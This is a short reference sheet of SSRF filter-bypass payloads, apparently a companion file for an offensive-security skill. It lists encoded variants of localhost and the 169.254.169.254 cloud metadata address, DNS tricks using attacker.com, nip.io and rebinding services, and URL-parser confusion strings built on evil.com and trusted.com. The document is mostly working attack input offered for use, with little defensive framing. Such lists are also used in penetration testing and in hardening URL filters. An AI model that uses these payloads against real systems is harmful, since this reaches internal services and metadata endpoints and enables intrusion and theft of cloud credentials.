# SSRF — IP Address Filter Bypass Techniques

> Companion to [SKILL.md](../SKILL.md). Full variant lists. DNS rebinding deep dive (TTL=0, rbndr.us, singularity) lives in [SCENARIOS.md](../SCENARIOS.md) section 2.

When `169.254.169.254`, `127.0.0.1`, `localhost` are blocked:

## Localhost Variants
```
127.0.0.1
127.1
127.0.1
127.000.000.001    ← octal padding
0x7f000001         ← hex
2130706433         ← decimal (0x7f000001)
0177.0000.0000.0001  ← octal
[::]               ← IPv6 loopback
[::1]              ← IPv6 loopback
[::ffff:127.0.0.1] ← IPv4-mapped IPv6
```

## 169.254.169.254 Variants
```
169.254.169.254
2852039166               ← decimal
0xa9fea9fe               ← hex
0251.0376.0251.0376      ← octal
[::ffff:169.254.169.254] ← IPv6
169.254.169.254.nip.io   ← DNS rebinding service
```

## Private Network Ranges
```
10.0.0.0/8
172.16.0.0/12
192.168.0.0/16
fc00::/7  ← IPv6 private
```

## Bypass Filter via DNS Input

If filter checks DNS-resolved IP (not hostname):
```
http://attacker.com/  ← DNS A record points to 169.254.169.254
```

Use DNS rebinding: initial lookup returns valid IP → passes filter → second request returns internal IP. See SCENARIOS.md section 2 for TTL=0 trick, `rbndr.us` service, and `singularity` framework.

## URL Parser Confusion Bypass

Different URL parsers disagree on what constitutes "host" (see SCENARIOS.md section 6 for full differential table):
```
http://evil.com#@trusted.com/         # Fragment vs authority confusion
http://trusted.com\@evil.com/         # Backslash as path separator
http://trusted.com%00@evil.com/       # Null byte truncation
http://evil.com%23@trusted.com/       # URL-encoded fragment
http://[::ffff:7f00:1]/              # IPv6-mapped IPv4 localhost
http://0x7f.0x00.0x00.0x01/          # Hex octets
http://0177.0.0.1/                   # Octal
```
